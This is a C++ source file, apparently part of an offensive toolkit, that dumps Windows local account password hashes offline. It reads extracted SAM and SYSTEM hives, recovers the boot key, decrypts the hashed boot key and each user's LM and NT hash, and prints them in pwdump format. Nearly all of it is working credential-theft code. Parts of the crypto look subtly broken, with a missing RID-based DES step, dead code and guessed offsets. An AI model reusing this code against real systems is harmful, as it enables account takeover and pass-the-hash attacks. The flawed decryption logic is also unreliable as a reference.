// Offline SAM + SYSTEM hash dump (Phase 4)
// No LSASS. Operates on hive files produced by pack local / file extract.
// Algorithms follow public offline hive decryption (creddump / secretsdump class).

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <bcrypt.h>
#include <stdio.h>
#include <string.h>
#include <string>
#include <vector>
#include <map>
#include <algorithm>
#include "hiveoracle/secrets.h"

#pragma comment(lib, "bcrypt.lib")

// ---------------------------------------------------------------------------
// Crypto helpers
// ---------------------------------------------------------------------------

static void rc4(const uint8_t* key, size_t klen, uint8_t* data, size_t dlen) {
    uint8_t s[256];
    for (int i = 0; i < 256; ++i) s[i] = (uint8_t)i;
    uint8_t j = 0;
    for (int i = 0; i < 256; ++i) {
        j = (uint8_t)(j + s[i] + key[i % klen]);
        std::swap(s[i], s[j]);
    }
    uint8_t i = 0;
    j = 0;
    for (size_t n = 0; n < dlen; ++n) {
        i++;
        j = (uint8_t)(j + s[i]);
        std::swap(s[i], s[j]);
        data[n] ^= s[(uint8_t)(s[i] + s[j])];
    }
}

static bool md5(const uint8_t* data, size_t len, uint8_t out[16]) {
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_HASH_HANDLE h = NULL;
    bool ok = false;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_MD5_ALGORITHM, NULL, 0) != 0)
        return false;
    if (BCryptCreateHash(alg, &h, NULL, 0, NULL, 0, 0) != 0) goto done;
    if (BCryptHashData(h, (PUCHAR)data, (ULONG)len, 0) != 0) goto done;
    if (BCryptFinishHash(h, out, 16, 0) != 0) goto done;
    ok = true;
done:
    if (h) BCryptDestroyHash(h);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

static bool aes128_cbc_decrypt(const uint8_t key[16], const uint8_t iv[16],
                               const uint8_t* ct, size_t ctlen, std::vector<uint8_t>& pt) {
    if (ctlen < 16 || (ctlen % 16) != 0) return false;
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE kh = NULL;
    bool ok = false;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0) != 0)
        return false;
    if (BCryptSetProperty(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                          (ULONG)sizeof(BCRYPT_CHAIN_MODE_CBC), 0) != 0)
        goto done;
    if (BCryptGenerateSymmetricKey(alg, &kh, NULL, 0, (PUCHAR)key, 16, 0) != 0)
        goto done;
    pt.resize(ctlen);
    ULONG cb = 0;
    uint8_t iv_copy[16];
    memcpy(iv_copy, iv, 16);
    if (BCryptDecrypt(kh, (PUCHAR)ct, (ULONG)ctlen, NULL, iv_copy, 16, pt.data(),
                      (ULONG)ctlen, &cb, 0) != 0)
        goto done;
    pt.resize(cb);
    ok = true;
done:
    if (kh) BCryptDestroyKey(kh);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

static std::string to_hex(const uint8_t* p, size_t n) {
    static const char* H = "0123456789abcdef";
    std::string s;
    s.resize(n * 2);
    for (size_t i = 0; i < n; ++i) {
        s[i * 2] = H[p[i] >> 4];
        s[i * 2 + 1] = H[p[i] & 0xf];
    }
    return s;
}

bool file_sha256_hex(const std::wstring& path, std::string& out_hex) {
    out_hex.clear();
    HANDLE f = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) return false;
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_HASH_HANDLE h = NULL;
    bool ok = false;
    uint8_t digest[32];
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA256_ALGORITHM, NULL, 0) != 0)
        goto done;
    if (BCryptCreateHash(alg, &h, NULL, 0, NULL, 0, 0) != 0) goto done;
    for (;;) {
        uint8_t buf[1 << 16];
        DWORD g = 0;
        if (!ReadFile(f, buf, sizeof(buf), &g, NULL)) goto done;
        if (g == 0) break;
        if (BCryptHashData(h, buf, g, 0) != 0) goto done;
    }
    if (BCryptFinishHash(h, digest, 32, 0) != 0) goto done;
    out_hex = to_hex(digest, 32);
    ok = true;
done:
    if (h) BCryptDestroyHash(h);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    CloseHandle(f);
    return ok;
}

// ---------------------------------------------------------------------------
// Minimal REGF hive reader
// ---------------------------------------------------------------------------

struct Hive {
    std::vector<uint8_t> data;
    uint32_t root_cell = 0; // relative to first hbin (0x1000)
};

static bool hive_load(const std::wstring& path, Hive& hv) {
    HANDLE f = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) {
        DWORD err = GetLastError();
        fwprintf(stderr, L"[-] open hive %ls failed (win32=%lu)\n", path.c_str(), err);
        if (err == ERROR_FILE_NOT_FOUND || err == ERROR_PATH_NOT_FOUND) {
            fwprintf(stderr,
                     L"    file not found — pass full paths to extracted hives, e.g.:\n"
                     L"      secrets dump --system out\\grab\\SYSTEM --sam out\\grab\\SAM\n"
                     L"    or run first (elevated):\n"
                     L"      grab local --volume \\\\.\\C: --out out\\grab\n");
        } else if (err == ERROR_ACCESS_DENIED) {
            fwprintf(stderr, L"    access denied — check path ACLs\n");
        }
        return false;
    }
    LARGE_INTEGER sz;
    if (!GetFileSizeEx(f, &sz) || sz.QuadPart < 0x2000 || sz.QuadPart > 256 * 1024 * 1024) {
        CloseHandle(f);
        return false;
    }
    hv.data.resize((size_t)sz.QuadPart);
    DWORD g = 0;
    if (!ReadFile(f, hv.data.data(), (DWORD)hv.data.size(), &g, NULL) || g != hv.data.size()) {
        CloseHandle(f);
        return false;
    }
    CloseHandle(f);
    if (memcmp(hv.data.data(), "regf", 4) != 0) {
        fprintf(stderr, "[-] not regf\n");
        return false;
    }
    // root cell offset at 0x24 (relative to first hbin base 0x1000)
    hv.root_cell = *(uint32_t*)(hv.data.data() + 0x24);
    return true;
}

static uint8_t* cell_ptr(Hive& hv, uint32_t off, uint32_t* size_out) {
    // off is relative to first hbin (file offset = 0x1000 + off)
    if (off == 0xFFFFFFFF) return nullptr;
    size_t fo = 0x1000ull + off;
    if (fo + 4 > hv.data.size()) return nullptr;
    int32_t sz = *(int32_t*)(hv.data.data() + fo);
    uint32_t asz = (uint32_t)(sz < 0 ? -sz : sz);
    if (fo + asz > hv.data.size() || asz < 4) return nullptr;
    if (size_out) *size_out = asz - 4;
    return hv.data.data() + fo + 4;
}

static std::wstring read_utf16(const uint8_t* p, uint32_t nbytes) {
    if (!p || nbytes < 2) return L"";
    uint32_t nchars = nbytes / 2;
    // trim trailing nulls
    while (nchars && ((const wchar_t*)p)[nchars - 1] == 0) nchars--;
    return std::wstring((const wchar_t*)p, nchars);
}

struct Nk {
    uint32_t self = 0;
    uint32_t parent = 0;
    uint32_t subkey_count = 0;
    uint32_t subkey_list = 0;
    uint32_t value_count = 0;
    uint32_t value_list = 0;
    uint32_t classname_off = 0;
    uint16_t classname_len = 0;
    uint16_t name_len = 0;
    std::wstring name;
    std::wstring classname;
};

static bool parse_nk(Hive& hv, uint32_t cell, Nk& nk) {
    uint32_t csz = 0;
    uint8_t* p = cell_ptr(hv, cell, &csz);
    if (!p || csz < 0x50 || memcmp(p, "nk", 2) != 0) return false;
    nk.self = cell;
    nk.parent = *(uint32_t*)(p + 0x10);
    nk.subkey_count = *(uint32_t*)(p + 0x14);
    nk.subkey_list = *(uint32_t*)(p + 0x1C);
    nk.value_count = *(uint32_t*)(p + 0x24);
    nk.value_list = *(uint32_t*)(p + 0x28);
    nk.classname_off = *(uint32_t*)(p + 0x30);
    nk.classname_len = *(uint16_t*)(p + 0x4A);
    nk.name_len = *(uint16_t*)(p + 0x48);
    if (0x4C + nk.name_len > csz) return false;
    // name is ASCII or UTF-16 depending on flags
    uint16_t flags = *(uint16_t*)(p + 0x02);
    if (flags & 0x20) { // compressed name (ASCII)
        nk.name.assign(nk.name_len, L'\0');
        for (uint16_t i = 0; i < nk.name_len; ++i) nk.name[i] = (wchar_t)p[0x4C + i];
    } else {
        nk.name = read_utf16(p + 0x4C, nk.name_len);
    }
    if (nk.classname_off != 0xFFFFFFFF && nk.classname_len) {
        uint32_t csz2 = 0;
        uint8_t* cn = cell_ptr(hv, nk.classname_off, &csz2);
        if (cn && csz2 >= nk.classname_len)
            nk.classname = read_utf16(cn, nk.classname_len);
    }
    return true;
}

// Enumerate subkeys of nk → list of (name, cell)
static bool enum_subkeys(Hive& hv, const Nk& nk,
                         std::vector<std::pair<std::wstring, uint32_t>>& out) {
    out.clear();
    if (!nk.subkey_count || nk.subkey_list == 0xFFFFFFFF) return true;
    uint32_t lsz = 0;
    uint8_t* list = cell_ptr(hv, nk.subkey_list, &lsz);
    if (!list || lsz < 4) return false;
    // lf/lh/li/ri
    char sig[3] = {(char)list[0], (char)list[1], 0};
    uint16_t count = *(uint16_t*)(list + 2);
    if (memcmp(list, "lf", 2) == 0 || memcmp(list, "lh", 2) == 0) {
        // entries: 4 byte offset + 4 byte hash
        for (uint16_t i = 0; i < count; ++i) {
            uint32_t off = 4 + i * 8;
            if (off + 8 > lsz) break;
            uint32_t sk = *(uint32_t*)(list + off);
            Nk child;
            if (!parse_nk(hv, sk, child)) continue;
            out.push_back({child.name, sk});
        }
    } else if (memcmp(list, "li", 2) == 0) {
        for (uint16_t i = 0; i < count; ++i) {
            uint32_t off = 4 + i * 4;
            if (off + 4 > lsz) break;
            uint32_t sk = *(uint32_t*)(list + off);
            Nk child;
            if (!parse_nk(hv, sk, child)) continue;
            out.push_back({child.name, sk});
        }
    } else if (memcmp(list, "ri", 2) == 0) {
        for (uint16_t i = 0; i < count; ++i) {
            uint32_t off = 4 + i * 4;
            if (off + 4 > lsz) break;
            uint32_t sublist = *(uint32_t*)(list + off);
            Nk fake = nk;
            fake.subkey_list = sublist;
            fake.subkey_count = 1;
            // recurse into sublist by parsing as list with high count — re-call on synthetic
            uint32_t lsz2 = 0;
            uint8_t* sl = cell_ptr(hv, sublist, &lsz2);
            if (!sl || lsz2 < 4) continue;
            uint16_t c2 = *(uint16_t*)(sl + 2);
            if (memcmp(sl, "lf", 2) == 0 || memcmp(sl, "lh", 2) == 0) {
                for (uint16_t j = 0; j < c2; ++j) {
                    uint32_t o2 = 4 + j * 8;
                    if (o2 + 8 > lsz2) break;
                    uint32_t sk = *(uint32_t*)(sl + o2);
                    Nk child;
                    if (!parse_nk(hv, sk, child)) continue;
                    out.push_back({child.name, sk});
                }
            } else if (memcmp(sl, "li", 2) == 0) {
                for (uint16_t j = 0; j < c2; ++j) {
                    uint32_t o2 = 4 + j * 4;
                    if (o2 + 4 > lsz2) break;
                    uint32_t sk = *(uint32_t*)(sl + o2);
                    Nk child;
                    if (!parse_nk(hv, sk, child)) continue;
                    out.push_back({child.name, sk});
                }
            }
            (void)fake;
        }
    } else {
        fprintf(stderr, "[-] unknown subkey list sig %s\n", sig);
        return false;
    }
    return true;
}

static bool find_subkey(Hive& hv, uint32_t parent_cell, const std::wstring& name,
                        uint32_t& out_cell) {
    Nk nk;
    if (!parse_nk(hv, parent_cell, nk)) return false;
    std::vector<std::pair<std::wstring, uint32_t>> kids;
    if (!enum_subkeys(hv, nk, kids)) return false;
    for (auto& k : kids) {
        if (_wcsicmp(k.first.c_str(), name.c_str()) == 0) {
            out_cell = k.second;
            return true;
        }
    }
    return false;
}

static bool open_path(Hive& hv, const std::vector<std::wstring>& parts, uint32_t& cell) {
    cell = hv.root_cell;
    for (auto& p : parts) {
        uint32_t next = 0;
        if (!find_subkey(hv, cell, p, next)) return false;
        cell = next;
    }
    return true;
}

struct Vk {
    std::wstring name;
    uint32_t type = 0;
    std::vector<uint8_t> data;
};

static bool parse_vk(Hive& hv, uint32_t cell, Vk& vk) {
    uint32_t csz = 0;
    uint8_t* p = cell_ptr(hv, cell, &csz);
    if (!p || csz < 0x14 || memcmp(p, "vk", 2) != 0) return false;
    uint16_t name_len = *(uint16_t*)(p + 0x02);
    uint32_t data_len = *(uint32_t*)(p + 0x04);
    uint32_t data_off = *(uint32_t*)(p + 0x08);
    vk.type = *(uint32_t*)(p + 0x0C);
    uint16_t flags = *(uint16_t*)(p + 0x10);
    // VK_FLAG_VALUE_COMP_NAME = 0x0001 → name is ASCII
    vk.name.clear();
    if (name_len > 0) {
        if (0x14 + name_len > csz) return false;
        if (flags & 0x0001) {
            vk.name.assign(name_len, L'\0');
            for (uint16_t i = 0; i < name_len; ++i) vk.name[i] = (wchar_t)p[0x14 + i];
        } else {
            vk.name = read_utf16(p + 0x14, name_len);
        }
    }

    bool inline_data = (data_len & 0x80000000) != 0;
    uint32_t dlen = data_len & 0x7FFFFFFF;
    if (inline_data) {
        // resident in data_off (up to 4 bytes)
        if (dlen > 4) dlen = 4;
        vk.data.resize(dlen);
        uint8_t tmp[4];
        memcpy(tmp, &data_off, 4);
        memcpy(vk.data.data(), tmp, dlen);
    } else if (dlen == 0) {
        vk.data.clear();
    } else {
        uint32_t dsz = 0;
        uint8_t* d = cell_ptr(hv, data_off, &dsz);
        if (!d || dsz < dlen) return false;
        if (dsz >= 2 && memcmp(d, "db", 2) == 0) return false;
        vk.data.assign(d, d + dlen);
    }
    return true;
}

static bool get_value(Hive& hv, uint32_t key_cell, const std::wstring& vname, Vk& out) {
    Nk nk;
    if (!parse_nk(hv, key_cell, nk)) return false;
    if (!nk.value_count || nk.value_list == 0xFFFFFFFF) return false;
    uint32_t lsz = 0;
    uint8_t* list = cell_ptr(hv, nk.value_list, &lsz);
    if (!list) return false;
    for (uint32_t i = 0; i < nk.value_count; ++i) {
        if ((i + 1) * 4 > lsz) break;
        uint32_t vc = *(uint32_t*)(list + i * 4);
        Vk vk;
        if (!parse_vk(hv, vc, vk)) continue;
        if (vname.empty() && vk.name.empty()) {
            out = std::move(vk);
            return true;
        }
        if (_wcsicmp(vk.name.c_str(), vname.c_str()) == 0) {
            out = std::move(vk);
            return true;
        }
    }
    return false;
}

// ---------------------------------------------------------------------------
// Bootkey + SAM
// ---------------------------------------------------------------------------

static bool get_bootkey(Hive& sys, std::vector<uint8_t>& bootkey) {
    bootkey.clear();
    // Select\Current
    uint32_t select_cell = 0;
    if (!open_path(sys, {L"Select"}, select_cell)) {
        fprintf(stderr, "[-] SYSTEM\\Select missing\n");
        return false;
    }
    Vk cur;
    if (!get_value(sys, select_cell, L"Current", cur) || cur.data.size() < 4) {
        fprintf(stderr, "[-] Select\\Current missing\n");
        return false;
    }
    uint32_t cs = *(uint32_t*)cur.data.data();
    wchar_t csname[32];
    swprintf_s(csname, L"ControlSet%03u", cs);
    fwprintf(stderr, L"[+] CurrentControlSet -> %ls\n", csname);

    const wchar_t* parts[] = {L"JD", L"Skew1", L"GBG", L"Data"};
    std::string scrambled;
    for (auto part : parts) {
        uint32_t cell = 0;
        if (!open_path(sys, {csname, L"Control", L"Lsa", part}, cell)) {
            fwprintf(stderr, L"[-] missing Lsa\\%ls\n", part);
            return false;
        }
        Nk nk;
        if (!parse_nk(sys, cell, nk) || nk.classname.size() < 8) {
            fwprintf(stderr, L"[-] bad class name on %ls\n", part);
            return false;
        }
        // classname is hex digits as UTF-16
        for (size_t i = 0; i < 8 && i < nk.classname.size(); ++i)
            scrambled.push_back((char)nk.classname[i]);
    }
    if (scrambled.size() != 32) {
        fprintf(stderr, "[-] bootkey class concat len %zu\n", scrambled.size());
        return false;
    }
    // hex decode
    uint8_t raw[16];
    for (int i = 0; i < 16; ++i) {
        unsigned v = 0;
        sscanf_s(scrambled.c_str() + i * 2, "%02x", &v);
        raw[i] = (uint8_t)v;
    }
    static const int p[16] = {0x8, 0x5, 0x4, 0x2, 0xb, 0x9, 0xd, 0x3,
                              0x0, 0x6, 0x1, 0xc, 0xe, 0xa, 0xf, 0x7};
    bootkey.resize(16);
    for (int i = 0; i < 16; ++i) bootkey[i] = raw[p[i]];
    // Printed by caller based on show_hashes policy
    return true;
}

static bool get_hbootkey(Hive& sam, const std::vector<uint8_t>& bootkey,
                         std::vector<uint8_t>& hboot) {
    hboot.clear();
    uint32_t acct = 0;
    if (!open_path(sam, {L"SAM", L"Domains", L"Account"}, acct)) {
        // some hives root is already SAM
        if (!open_path(sam, {L"Domains", L"Account"}, acct)) {
            fprintf(stderr, "[-] SAM Domains\\Account missing\n");
            return false;
        }
    }
    Vk F;
    if (!get_value(sam, acct, L"F", F) || F.data.size() < 0xA0) {
        fprintf(stderr, "[-] Account\\F missing/short\n");
        return false;
    }
    // Win10+: revision at 0x00, keys at different offsets
    // Check for AES (keys_offset pattern) — F[0] == 3 for newer?
    uint32_t rev = F.data[0];
    if (rev == 3 || F.data.size() > 0xA0) {
        // AES hashed boot key (common Win10+)
        // Structure: salt 16 @ 0x78? — secretsdump uses:
        // keys1 offset etc. Simplified: look for AES blob
        // From impacket: if F[0x00] == 2 RC4, if 3 AES
        if (F.data[0] == 2) {
            // RC4 path
            uint8_t aqwerty[] = "!@#$%^&*()qwertyUIOPAzxcvbnmQQQQQQQQQQQQ)(*@&%";
            uint8_t anum[] = "0123456789012345678901234567890123456789";
            // RC4Key = MD5(F[0x70:0x80] + qwerty + bootkey + anum)
            uint8_t md5in[16 + 37 + 16 + 41];
            memcpy(md5in, F.data.data() + 0x70, 16);
            memcpy(md5in + 16, aqwerty, 37);
            memcpy(md5in + 16 + 37, bootkey.data(), 16);
            memcpy(md5in + 16 + 37 + 16, anum, 41);
            uint8_t rc4key[16];
            if (!md5(md5in, 16 + 37 + 16 + 41, rc4key)) return false;
            hboot.assign(F.data.begin() + 0x80, F.data.begin() + 0x80 + 32);
            rc4(rc4key, 16, hboot.data(), hboot.size());
            hboot.resize(16);
            return true;
        }
        // AES (revision 3)
        // F[0x68] salt 16, encrypted hbootkey 32 at 0x88, IV?
        // impacket SAMR_AES:
        // salt = F[0x78:0x88], data = F[0x88:0xA8]
        if (F.data.size() < 0xA8) return false;
        uint8_t salt[16], enc[32];
        memcpy(salt, F.data.data() + 0x78, 16);
        memcpy(enc, F.data.data() + 0x88, 32);
        // key = bootkey (16), AES-CBC decrypt enc with IV=salt
        std::vector<uint8_t> pt;
        if (!aes128_cbc_decrypt(bootkey.data(), salt, enc, 32, pt) || pt.size() < 16)
            return false;
        hboot.assign(pt.begin(), pt.begin() + 16);
        fprintf(stderr, "[+] hbootkey: AES path OK\n");
        return true;
    }
    // Classic RC4
    uint8_t aqwerty[] = "!@#$%^&*()qwertyUIOPAzxcvbnmQQQQQQQQQQQQ)(*@&%";
    uint8_t anum[] = "0123456789012345678901234567890123456789";
    uint8_t md5in[16 + 37 + 16 + 41];
    memcpy(md5in, F.data.data() + 0x70, 16);
    memcpy(md5in + 16, aqwerty, 37);
    memcpy(md5in + 16 + 37, bootkey.data(), 16);
    memcpy(md5in + 16 + 37 + 16, anum, 41);
    uint8_t rc4key[16];
    if (!md5(md5in, sizeof(md5in), rc4key)) return false;
    hboot.assign(F.data.begin() + 0x80, F.data.begin() + 0x80 + 32);
    rc4(rc4key, 16, hboot.data(), 32);
    hboot.resize(16);
    fprintf(stderr, "[+] hbootkey: RC4 path OK\n");
    return true;
}

static bool decrypt_hash(const std::vector<uint8_t>& hboot, uint32_t rid,
                         const uint8_t* enc, size_t enclen, bool is_nt,
                         std::vector<uint8_t>& out16) {
    out16.assign(16, 0);
    if (enclen == 0) return true; // empty
    if (enclen == 16) {
        // RC4 single
        uint8_t s1[] = {0x4B, 0x47, 0x53, 0x21, 0x40, 0x23, 0x24, 0x25}; // KGS!@#$%
        // rid des key material
        uint8_t rid_le[4];
        memcpy(rid_le, &rid, 4);
        uint8_t md5in[16 + 4 + 8];
        memcpy(md5in, hboot.data(), 16);
        memcpy(md5in + 16, rid_le, 4);
        memcpy(md5in + 20, is_nt ? (const uint8_t*)"NTPASSWORD\0" : (const uint8_t*)"LMPASSWORD\0",
               is_nt ? 11 : 11);
        // Actually MD5(hbootkey + RID + "NTPASSWORD\0")
        const char* const_str = is_nt ? "NTPASSWORD" : "LMPASSWORD";
        size_t cslen = strlen(const_str) + 1;
        std::vector<uint8_t> m(16 + 4 + cslen);
        memcpy(m.data(), hboot.data(), 16);
        memcpy(m.data() + 16, rid_le, 4);
        memcpy(m.data() + 20, const_str, cslen);
        uint8_t key[16];
        if (!md5(m.data(), m.size(), key)) return false;
        out16.assign(enc, enc + 16);
        rc4(key, 16, out16.data(), 16);
        (void)s1;
        return true;
    }
    if (enclen >= 24 && enc[0] == 1) {
        // AES hash (Windows 10+): struct with salt + enc
        // uint16 revision, uint16 len, ... salt 16, data
        // Simplified layout from secretsdump: offset 8 salt 16, enc 16 at 0x18
        if (enclen < 0x28) return false;
        const uint8_t* salt = enc + 8;
        const uint8_t* ct = enc + 24;
        size_t ctlen = 16;
        // key = MD5? No AES with hbootkey
        // impacket: AES.decrypt(hbootkey, salt, data)
        std::vector<uint8_t> pt;
        if (!aes128_cbc_decrypt(hboot.data(), salt, ct, ctlen, pt) || pt.size() < 16)
            return false;
        out16.assign(pt.begin(), pt.begin() + 16);
        return true;
    }
    if (enclen >= 20) {
        // try AES style with different offsets
        const uint8_t* salt = enc + 0;
        const uint8_t* ct = enc + 16;
        if (enclen >= 32) {
            std::vector<uint8_t> pt;
            if (aes128_cbc_decrypt(hboot.data(), salt, ct, 16, pt) && pt.size() >= 16) {
                out16.assign(pt.begin(), pt.begin() + 16);
                return true;
            }
        }
    }
    return false;
}

static bool parse_user_v(const std::vector<uint8_t>& V, std::wstring& name, uint32_t& rid,
                         std::vector<uint8_t>& lm_enc, std::vector<uint8_t>& nt_enc) {
    if (V.size() < 0xCC) return false;
    // offsets relative to 0xCC
    auto u16 = [&](size_t o) -> uint32_t { return *(uint32_t*)(V.data() + o); };
    uint32_t name_off = u16(0x0C) + 0xCC;
    uint32_t name_len = u16(0x10);
    uint32_t lm_off = u16(0x9C) + 0xCC;
    uint32_t lm_len = u16(0xA0);
    uint32_t nt_off = u16(0xA8) + 0xCC;
    uint32_t nt_len = u16(0xAC);
    if (name_off + name_len > V.size()) return false;
    name = read_utf16(V.data() + name_off, name_len);
    if (lm_off + lm_len <= V.size() && lm_len)
        lm_enc.assign(V.data() + lm_off, V.data() + lm_off + lm_len);
    if (nt_off + nt_len <= V.size() && nt_len)
        nt_enc.assign(V.data() + nt_off, V.data() + nt_off + nt_len);
    (void)rid;
    return true;
}

bool secrets_dump_sam(const std::wstring& system_path, const std::wstring& sam_path,
                      std::vector<SamUserHash>& users, std::string& bootkey_hex,
                      bool show_hashes) {
    users.clear();
    bootkey_hex.clear();
    Hive sys, sam;
    if (!hive_load(system_path, sys)) return false;
    if (!hive_load(sam_path, sam)) return false;

    std::vector<uint8_t> bootkey, hboot;
    if (!get_bootkey(sys, bootkey)) return false;
    bootkey_hex = to_hex(bootkey.data(), bootkey.size());
    if (show_hashes)
        fprintf(stderr, "[+] bootkey: %s\n", bootkey_hex.c_str());
    else
        fprintf(stderr, "[+] bootkey: (redacted — use --show-hashes to print)\n");
    if (!get_hbootkey(sam, bootkey, hboot)) return false;

    uint32_t users_key = 0;
    if (!open_path(sam, {L"SAM", L"Domains", L"Account", L"Users"}, users_key) &&
        !open_path(sam, {L"Domains", L"Account", L"Users"}, users_key)) {
        fprintf(stderr, "[-] Users key missing\n");
        return false;
    }
    Nk uk;
    if (!parse_nk(sam, users_key, uk)) return false;
    std::vector<std::pair<std::wstring, uint32_t>> kids;
    if (!enum_subkeys(sam, uk, kids)) return false;

    fprintf(stderr, "[*] users%s:\n",
            show_hashes ? "" : " (hashes redacted on console; full in --out file)");
    for (auto& k : kids) {
        if (_wcsicmp(k.first.c_str(), L"Names") == 0) continue;
        uint32_t rid = 0;
        if (swscanf_s(k.first.c_str(), L"%x", &rid) != 1) continue;
        Vk V;
        if (!get_value(sam, k.second, L"V", V)) continue;
        std::wstring uname;
        std::vector<uint8_t> lm_enc, nt_enc;
        uint32_t dummy = rid;
        if (!parse_user_v(V.data, uname, dummy, lm_enc, nt_enc)) continue;

        SamUserHash u;
        u.name = uname;
        u.rid = rid;
        std::vector<uint8_t> lm, nt;
        if (!lm_enc.empty() && decrypt_hash(hboot, rid, lm_enc.data(), lm_enc.size(), false, lm))
            u.lm_hash = to_hex(lm.data(), 16);
        else
            u.lm_hash = "aad3b435b51404eeaad3b435b51404ee";
        if (!nt_enc.empty() && decrypt_hash(hboot, rid, nt_enc.data(), nt_enc.size(), true, nt))
            u.nt_hash = to_hex(nt.data(), 16);
        else
            u.nt_hash = "31d6cfe0d16ae931b73c59d7e0c089c0";

        if (show_hashes)
            fwprintf(stderr, L"  %ls:%u:%hs:%hs:::\n", u.name.c_str(), u.rid,
                     u.lm_hash.c_str(), u.nt_hash.c_str());
        else
            fwprintf(stderr, L"  %ls:%u:***:***:::\n", u.name.c_str(), u.rid);
        users.push_back(std::move(u));
    }
    fprintf(stderr, "[+] %zu user hash(es)\n", users.size());
    return !users.empty();
}
